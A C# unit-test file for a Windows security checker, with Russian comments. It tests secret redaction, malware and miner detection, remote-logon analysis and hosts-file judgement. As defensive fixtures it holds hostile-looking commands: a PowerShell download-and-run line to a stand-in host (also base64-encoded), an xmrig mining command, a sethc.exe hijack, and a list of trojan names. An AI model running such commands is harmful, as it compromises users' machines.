using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Reflection;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using PcCheck.Checks;
using PcCheck.Collect;
using PcCheck.Model;
using Xunit;

namespace PcCheck.Tests
{
    /// <summary>Ошибки правил, найденные проверкой перед выпуском: ложные тревоги, утечки в отчёт и «чисто» там, где не смотрели.</summary>
    public sealed class ReviewRuleTests
    {
        private const string Home = @"C:\Users\Мария\";

        private static Snapshot With(Action<Snapshot> fill)
        {
            Snapshot s = Sample.CleanPc();
            fill(s);
            return s;
        }

        private static ConnectionFact Online(int process, string address = "203.0.113.9") => new ConnectionFact { ProcessId = process, RemoteAddress = address, RemotePort = 443, LocalAddress = "192.168.1.2" };

        [Theory]
        [InlineData(700, @"Программа: C:\Windows\System32\svchost.exe")]
        [InlineData(4, "Программа: системная")]
        [InlineData(5555, "Программа: неизвестна")]
        public void Open_entrance_names_its_program(int process, string expected)
        {
            Snapshot s = With(x => x.Connections.Add(new ConnectionFact { Listening = true, LocalAddress = "0.0.0.0", LocalPort = 5900, ProcessId = process }));
            Assert.Contains(expected, s.Check("remote-ports").Findings.Single().Details);
        }

        /// <summary>Шаги идут одновременно: проверка обязана ждать каждый, чьи данные читает.</summary>
        [Theory]
        [InlineData("remote-ports", "processes")]
        [InlineData("remote-tools", "tasks")]
        public void Check_waits_for_everything_it_reads(string check, string step) => Assert.Contains(step, CheckList.All.Single(c => c.Id == check).Needs);

        [Theory]
        [InlineData("Κίνδυνος", "ΚΙΝΔΥΝΟΣ")]
        [InlineData("Не проверено", "НЕ ПРОВЕРЕНО")]
        [InlineData("К сведению: й", "К СВЕДЕНИЮ: Й")]
        [InlineData("À vérifier", "À VÉRIFIER")]
        public void Capital_letters_follow_the_language(string text, string expected) => Assert.Equal(expected, ReportText.Capitals(text));

        [Fact]
        public void Unread_list_does_not_prove_that_a_remote_tool_is_closed()
        {
            foreach (string step in new[] { null, "processes", "tasks" })
            {
                Snapshot s = With(x => x.Installed.Add(new InstalledProgram { Name = "AnyDesk" }));
                if (step != null) s.Failed[step] = "Ошибка чтения";
                Assert.Equal(step == null, s.Check("remote-tools").Findings.Single().Title.Contains("не запущена"));
            }
        }

        [Theory]
        [InlineData("kaspersky.ru", Level.Danger)]
        [InlineData("www.drweb.com", Level.Danger)]
        [InlineData("free.drweb.ru", Level.Danger)]
        [InlineData("update.eset.com", Level.Danger)]
        [InlineData("fe2.update.microsoft.com", Level.Danger)]
        [InlineData("download.windowsupdate.com", Level.Danger)]
        [InlineData("wdcp.microsoft.com", Level.Danger)]
        [InlineData("definitionupdates.microsoft.com", Level.Danger)]
        [InlineData("dl.delivery.mp.microsoft.com", Level.Danger)]
        [InlineData("www.microsoft.com", Level.Danger)]
        [InlineData("vortex.data.microsoft.com", Level.Ok)]
        [InlineData("watson.telemetry.microsoft.com", Level.Ok)]
        [InlineData("settings-win.data.microsoft.com", Level.Ok)]
        [InlineData("telemetry.microsoft.com", Level.Ok)]
        [InlineData("statsfe2.update.microsoft.com", Level.Ok)]
        [InlineData("v7event.stats.avast.com", Level.Ok)]
        [InlineData("stats.avg.com", Level.Ok)]
        [InlineData("notmicrosoft.com", Level.Ok)]
        public void Blocked_updates_are_told_from_blocked_telemetry(string site, Level expected) => Assert.Equal(expected, With(s => s.Settings.Hosts.Add("0.0.0.0 " + site)).Check("hosts").Level);

        [Theory]
        [InlineData("::ffff:192.168.1.5", false, "192.168.1.5")]
        [InlineData("::ffff:10.0.0.7", false, "10.0.0.7")]
        [InlineData("::ffff:127.0.0.1", false, "127.0.0.1")]
        [InlineData("::ffff:203.0.113.9", true, "203.0.113.9")]
        [InlineData("fe80::1%4", false, "fe80::1%4")]
        public void Address_wrapped_in_ipv6_is_the_same_address(string address, bool outside, string plain)
        {
            Assert.Equal(outside, Judgement.IsPublic(address));
            Assert.Equal(plain, JournalCollector.Plain(address));
        }

        private const string Password = "Secret77", Token = "ghpQ8sZ1Token", Wallet = "48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD";

        /// <summary>Отчёт предлагают отправить другому человеку, поэтому смотрим на готовый текст, а не на отдельные строки.</summary>
        [Fact]
        public void Report_shows_no_password_token_or_wallet()
        {
            string secret = $"--password={Password} --token {Token} -u {Wallet}";
            string evil = "iex (iwr https://a.example/x.ps1) " + secret;
            string encoded = "-enc " + Convert.ToBase64String(Encoding.Unicode.GetBytes(evil));
            Snapshot s = With(x =>
            {
                x.Processes.Add(Sample.Process(50, @"C:\Tools\xmrig.exe", Sample.Unsigned(), "-o stratum+tcp://pool.example:3333 " + secret));
                x.Processes.Add(Sample.Process(51, @"C:\Windows\System32\powershell.exe", Sample.Microsoft(), encoded));
                x.Processes.Add(Sample.Process(52, @"C:\Windows\System32\powershell.exe", Sample.Microsoft(), "-c " + evil));
                x.Processes.Add(Sample.Process(53, @"C:\Windows\System32\cmd.exe", Sample.Microsoft(), $@"/c C:\a --password={Password} C:\Windows\Temp\a.bat"));
                x.Processes.Last().CommandLine = $@"/c C:\a --password={Password} C:\Windows\Temp\a.bat";
                foreach (List<AutostartFact> list in new[] { x.RunEntries, x.Tasks, x.Services })
                {
                    list.Add(Sample.Autostart("Майнер", @"C:\Tools\xmrig.exe", Sample.Unsigned(), secret));
                    list.Add(Sample.Autostart("Код", @"C:\Windows\System32\powershell.exe", Sample.Microsoft(), encoded));
                    list.Add(Sample.Autostart("Нет", @"C:\a --password=" + Password, new FileFacts()));
                }
                x.WmiConsumers.Add(new WmiConsumerFact { Name = "x", Type = "CommandLineEventConsumer", Command = "powershell " + evil });
                x.Settings.RunDialogHistory.Add("powershell " + encoded);
                x.Settings.RunDialogHistory.Add("powershell -c " + evil);
                x.Settings.Proxies.Add($"http://user:{Password}@proxy.example:8080");
                x.Hijacks.Add(new HijackFact { Kind = "debugger", Target = "sethc.exe", Value = "cmd.exe " + secret, Location = "HKLM" });
                x.Defender.Threats.Add(new ThreatFact { Name = "Trojan:Win32/Agent", Active = true, When = Sample.Now, Resources = { @"CmdLine:_C:\Windows\System32\cmd.exe " + secret } });
                x.AddJournal(new[] { new JournalFact { Kind = JournalKind.ServiceInstalled, When = Sample.Now, Text = "x", Command = "powershell " + encoded, File = Sample.Process(1, @"C:\Windows\System32\powershell.exe", Sample.Microsoft()).File } });
            });

            ScanReport report = s.Report();
            string text = ReportText.Build(report);
            foreach (string check in new[] { "miner-programs", "unusual", "run", "tasks", "services", "wmi", "run-dialog", "proxy", "hijacks", "threats", "new-services" })
                Assert.NotEmpty(report.Results.Single(r => r.Id == check).Findings);
            string past = string.Join("\n", Timeline.Build(s).Select(e => e.Title + "\n" + e.Detail));
            foreach (string shown in new[] { text, past })
            {
                foreach (string hidden in new[] { Password, Token, Wallet.Substring(0, 20) }) Assert.DoesNotContain(hidden, shown);
                Assert.DoesNotContain(encoded.Substring(5, 60), shown);
            }
            Assert.Contains("Расшифровка: iex (iwr https://a.example/x.ps1)", text);
        }

        [Theory]
        [InlineData("-o stratum+tcp://0x1234567890abcdef1234567890abcdef12345678.rig@eth.example:4444")]
        [InlineData("--user 0x1234567890abcdef1234567890abcdef12345678.rig")]
        [InlineData("-wal RQq1234567890abcdef1234567890abcdef")]
        [InlineData("--wallet=1234567890abcdef")]
        public void Wallet_is_hidden_however_it_is_written(string command) => Assert.DoesNotContain("1234567890abcdef", Secrets.Hide(command));

        [Theory]
        [InlineData("python -u build.py C:\\work\\longscriptnamewithoutspaces.py")]
        [InlineData("curl --user-agent Mozilla https://a.example")]
        [InlineData("-w hidden -e R2V0LURhdGU7IEdldC1Qcm9jZXNz")]
        public void Ordinary_arguments_are_not_taken_for_a_wallet(string command) => Assert.Equal(command, Secrets.Hide(command));

        [Fact]
        public void Calm_encoded_command_stays_visible()
        {
            string command = "-enc " + Convert.ToBase64String(Encoding.Unicode.GetBytes("Get-Date; Get-Process"));
            Assert.Equal(command, Secrets.Hide(command));
        }

        [Theory]
        [InlineData("Get-Date; Get-Process", "", 0)]
        [InlineData("Get-Date; Get-Process", "-w hidden ", 1)]
        [InlineData("& ([scriptblock]::Create($a + $b))", "", 1)]
        public void Encoded_command_of_a_running_program_is_judged_by_its_content(string inside, string flags, int found)
        {
            const string shell = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
            string command = flags + "-enc " + Convert.ToBase64String(Encoding.Unicode.GetBytes(inside));
            Snapshot running = With(x => x.Processes.Add(Sample.Process(60, shell, Sample.Microsoft(), command)));
            Snapshot startup = With(x => x.RunEntries.Add(Sample.Autostart("Код", shell, Sample.Microsoft(), command)));
            bool Odd(Snapshot x, Level level) => CheckList.All.SelectMany(c => c.Run(x).Findings).Any(f => f.Level == level && f.Details.Any(d => d.Contains(inside)));
            Assert.Equal(found == 1, Odd(running, Level.Warning));
            Assert.True(Odd(startup, Level.Danger));
        }

        [Theory]
        [InlineData(Home + "x.exe", Zone.Profile)]
        [InlineData(Home + @"Игры\tool\tool.exe", Zone.Profile)]
        [InlineData(Home + @"OneDrive\Рабочий стол\x.exe", Zone.Profile)]
        [InlineData(Home + @"AppData\Local\Programs\App\app.exe", Zone.Profile)]
        [InlineData(Home + @"AppData\Local\Temp\x.exe", Zone.Unusual)]
        [InlineData(@"C:\Users\Public\x.exe", Zone.Unusual)]
        [InlineData(@"C:\Program Files\App\users\one\app.exe", Zone.Normal)]
        [InlineData(@"D:\Games\game.exe", Zone.Normal)]
        public void Whole_user_folder_is_open_for_writing(string path, Zone expected) => Assert.Equal(expected, Judgement.ZoneOf(path));

        [Fact]
        public void Signature_still_vouches_for_a_program_in_the_user_folder()
        {
            foreach (string path in new[] { Home + "x.exe", Home + @"OneDrive\x.exe", Home + @"AppData\Local\Programs\App\app.exe" })
            {
                Func<FileFacts, Snapshot> place = file => With(s =>
                {
                    s.RunEntries.Add(Sample.Autostart("Запись", path, file));
                    s.Processes.Add(Sample.Process(50, path, file));
                    s.Load.Add(new LoadFact { ProcessId = 50, Cpu = 60, Path = path });
                    s.Connections.Add(Online(50));
                });
                Assert.Equal(Level.Warning, place(Sample.Unsigned()).Check("run").Level);
                Snapshot signed = place(Sample.Signed("Someone"));
                foreach (string check in new[] { "run", "unusual", "internet" }) Assert.Equal(Level.Ok, signed.Check(check).Level);
                Assert.Equal(Level.Info, signed.Check("load").Level);
            }
        }

        [Fact]
        public void Kernel_under_load_is_called_by_its_name()
        {
            Finding finding = With(x => x.Load.Add(new LoadFact { ProcessId = 4, Cpu = 45 })).Check("load").Findings.Single();
            Assert.Equal(Level.Info, finding.Level);
            Assert.Equal("System сильно грузит компьютер", finding.Title);
        }

        [Theory]
        [InlineData(null)]
        [InlineData(Home + @"AppData\Local\Temp\a.exe")]
        public void Without_the_list_of_processes_nobody_is_called_closed(string path)
        {
            Snapshot s = With(x => x.Load.Add(new LoadFact { ProcessId = 777, Cpu = 80, Path = path }));
            Assert.Contains("закрылась", s.Check("load").Findings.Single().Title);
            s.Failed["processes"] = "Ошибка чтения";
            CheckResult result = s.Check("load");
            Assert.DoesNotContain("закрылась", result.Findings.Single().Title);
            Assert.Equal(Level.Info, result.Level);
            Assert.Equal("Ошибка чтения", result.Gap);
        }

        [Theory]
        [InlineData("warzone2100.exe", false)]
        [InlineData("quasar-app.exe", false)]
        [InlineData("Redline Racer.exe", false)]
        [InlineData("havocengine.exe", false)]
        [InlineData("vidarr.exe", false)]
        [InlineData("dcrates.exe", false)]
        [InlineData("AsyncClientDemo.exe", false)]
        [InlineData("warzone.exe", true)]
        [InlineData("WarzoneRAT.exe", true)]
        [InlineData("Quasar.exe", true)]
        [InlineData("quasar (1).exe", true)]
        [InlineData("RedLineStealer.exe", true)]
        [InlineData("LummaC2.exe", true)]
        [InlineData("sliver-client.exe", true)]
        [InlineData("AsyncClient.exe", true)]
        [InlineData("remcos_agent.exe", true)]
        [InlineData("xworm v5.6.exe", true)]
        public void Trojan_is_not_every_name_that_begins_like_one(string name, bool trojan)
        {
            string path = @"D:\Games\" + name;
            Snapshot s = With(x =>
            {
                x.Processes.Add(Sample.Process(50, path, Sample.Unsigned()));
                x.Launches.Add(new LaunchFact { Name = name, Path = path, When = Sample.Now.AddDays(-1), Source = "Prefetch" });
            });
            foreach (string check in new[] { "unusual", "launches" }) Assert.Equal(trojan, s.Check(check).Level == Level.Danger);
            Assert.Equal(trojan ? Trait.Trojan : Trait.None, Traits.Of(path, null));
        }

        [Fact]
        public void Autostart_without_a_file_is_listed_but_does_not_alarm()
        {
            foreach (string check in new[] { "run", "tasks", "services" })
            {
                AutostartFact lost = Sample.Autostart("Игра", @"Z:\Games\game.exe", new FileFacts()), locked = Sample.Autostart("Закрыт", @"C:\Tools\a.exe", new FileFacts { Unreadable = true });
                Snapshot s = Sample.CleanPc();
                (check == "run" ? s.RunEntries : check == "tasks" ? s.Tasks : s.Services).AddRange(new[] { lost, lost, locked });
                Finding finding = s.Check(check).Findings.Single();
                Assert.Equal(Level.Info, finding.Level);
                Assert.Equal(new[] { @"Игра: Z:\Games\game.exe" }, finding.Details);
            }
        }

        [Fact]
        public void Library_missing_behind_a_windows_program_is_listed_too()
        {
            AutostartFact entry = Sample.Autostart("Звук", @"C:\Windows\System32\rundll32.exe", Sample.Microsoft(), @"D:\Old\a.dll,Run");
            entry.Payload = new FileFacts { Path = @"D:\Old\a.dll" };
            Assert.Contains(@"Звук: D:\Old\a.dll", With(s => s.RunEntries.Add(entry)).Check("run").Findings.Single().Details);
        }

        [Fact]
        public void Nobody_vouches_for_a_program_that_was_not_seen()
        {
            Assert.Equal(Level.Ok, With(s => s.Connections.AddRange(new[] { Online(1200), Online(4) })).Check("internet").Level);
            foreach (FileFacts file in new[] { null, new FileFacts(), new FileFacts { Exists = true, Unreadable = true }, new FileFacts { Exists = true } })
            {
                CheckResult result = With(s =>
                {
                    s.Connections.Add(Online(50));
                    s.Processes.Add(Sample.Process(50, @"C:\Tools\app.exe", file ?? Sample.Unsigned()));
                    if (file == null) s.Processes.Last().File = null;
                }).Check("internet");
                Assert.Equal(Level.Skipped, result.Level);
                Assert.Contains("app.exe", result.Gap);
            }
            Assert.Contains("номер 51", With(s => s.Connections.Add(Online(51))).Check("internet").Gap);
        }

        private static JournalFact Fact(JournalKind kind, double seconds, string address, string text = null, bool unconfirmed = false) =>
            new JournalFact { Kind = kind, When = Sample.Now.AddHours(-3).AddSeconds(seconds), User = "Мария", Address = address, Text = text, Unconfirmed = unconfirmed };

        [Fact]
        public void One_logon_from_three_journals_is_counted_once()
        {
            // Записи по обе стороны от границы минуты.
            Snapshot s = With(x => x.AddJournal(new[]
            {
                Fact(JournalKind.NetworkLogon, 57, "203.0.113.9", "3"), Fact(JournalKind.RemoteDesktopLogon, 58, "203.0.113.9", unconfirmed: true),
                Fact(JournalKind.NetworkLogon, 61, "203.0.113.9", "10"), Fact(JournalKind.RemoteDesktopLogon, 62, "203.0.113.9"),
                Fact(JournalKind.RemoteDesktopLogon, 3600, "203.0.113.9"),
            }));
            Finding finding = s.Check("remote-history").Findings.Single();
            Assert.Equal(Level.Danger, finding.Level);
            Assert.Contains("Сколько раз за 30 дней: 2", finding.Details);
            Assert.Equal(2, Timeline.Build(s).Count);
        }

        [Fact]
        public void Opened_logon_screen_is_not_called_a_logon()
        {
            Snapshot s = With(x => x.AddJournal(new[] { Fact(JournalKind.RemoteDesktopLogon, 0, "203.0.113.9", unconfirmed: true) }));
            Finding finding = s.Check("remote-history").Findings.Single();
            Assert.Equal(Level.Warning, finding.Level);
            Assert.DoesNotContain("заходили", finding.Title);
            Assert.StartsWith("К компьютеру подключались", Timeline.Build(s).Single().Title);
        }

        [Theory]
        [InlineData("192.168.1.7", false)]
        [InlineData("203.0.113.9", true)]
        public void Old_password_of_an_own_device_is_not_called_guessing(string address, bool guessing)
        {
            Finding finding = With(s => s.AddJournal(Enumerable.Range(0, 20).Select(i => Fact(JournalKind.FailedLogon, i * 60, address)))).Check("remote-history").Findings.Single();
            Assert.Equal(Level.Warning, finding.Level);
            Assert.Equal(guessing, finding.Title.Contains("подбирает"));
        }

        [Theory]
        [InlineData("winvnc4.exe", "RealVNC", "TigerVNC")]
        [InlineData("winvnc.exe", "UltraVNC", null)]
        public void One_server_is_not_named_as_somebody_elses(string file, string first, string second)
        {
            IEnumerable<string> names = Catalog.RemoteTools.Where(t => t.Pattern.IsMatch(file)).Select(t => t.Name);
            Assert.Equal(new[] { first, second }.Where(n => n != null), names);
        }

        private static T In<T>(string culture, Func<T> act)
        {
            CultureInfo before = Thread.CurrentThread.CurrentCulture;
            Thread.CurrentThread.CurrentCulture = new CultureInfo(culture);
            try
            {
                return act();
            }
            finally
            {
                Thread.CurrentThread.CurrentCulture = before;
            }
        }

        /// <summary>На турецкой Windows заглавная I без этого флага не совпадает с маленькой i.</summary>
        [Fact]
        public void Every_pattern_works_the_same_in_any_country()
        {
            IEnumerable<FieldInfo> fields = typeof(Catalog).Assembly.GetTypes().Where(t => t.Namespace == typeof(Catalog).Namespace)
                .SelectMany(t => t.GetFields(BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic)).Where(f => f.FieldType == typeof(Regex));
            Assert.All(fields, f =>
            {
                RegexOptions options = ((Regex)f.GetValue(null)).Options;
                Assert.True((options & RegexOptions.IgnoreCase) == 0 || (options & RegexOptions.CultureInvariant) != 0, f.DeclaringType.Name + "." + f.Name);
            });

            var stub = new HijackFact { Kind = "debugger", Target = "CompatTelRunner.exe", Value = "TASKKILL.EXE" };
            Assert.Contains("заблокирован", In("tr-TR", () => With(s => s.Hijacks.Add(stub)).Check("hijacks")).Findings.Single().Title);
        }

        [Fact]
        public void Date_of_installation_does_not_depend_on_the_calendar()
        {
            Snapshot s = With(x => x.Installed.Add(new InstalledProgram { Name = "AnyDesk", InstallDate = "20260201" }));
            Assert.Contains("Установлена: " + Words.Day(new DateTime(2026, 2, 1)), In("th-TH", () => s.Check("remote-tools")).Findings.Single().Details);
        }

        [Fact]
        public void Huge_file_is_searched_from_the_start_and_never_called_clean()
        {
            string path = Path.Combine(Path.GetTempPath(), Guid.NewGuid() + ".bin");
            byte[] words = Encoding.ASCII.GetBytes("stratum+tcp://%s donate-level randomx");
            try
            {
                foreach (bool atStart in new[] { true, false })
                {
                    using (var file = new FileStream(path, FileMode.Create))
                    {
                        file.SetLength(70L << 20);
                        file.Position = atStart ? 0 : 68L << 20;
                        file.Write(words, 0, words.Length);
                    }
                    FileFacts facts = Sample.Unsigned();
                    ProcessFact process = Sample.Process(50, path, facts);
                    MinerWords.Look(facts);
                    Assert.Equal(atStart, facts.MinerInside);
                    CheckResult result = With(s => s.Processes.Add(process)).Check("miner-programs");
                    Assert.Equal(atStart ? Level.Warning : Level.Skipped, result.Level);
                    if (!atStart) Assert.Contains(process.Name, result.Gap);
                }
            }
            finally
            {
                File.Delete(path);
            }
        }

        [Theory]
        [InlineData("xtajit64.dll", true)]
        [InlineData("xtajit.dll", true)]
        [InlineData("xtall.dll", false)]
        public void Emulator_of_arm_windows_creates_code_on_the_fly(string library, bool expected) => Assert.Equal(expected, Catalog.Compiler.IsMatch(library));
    }
}
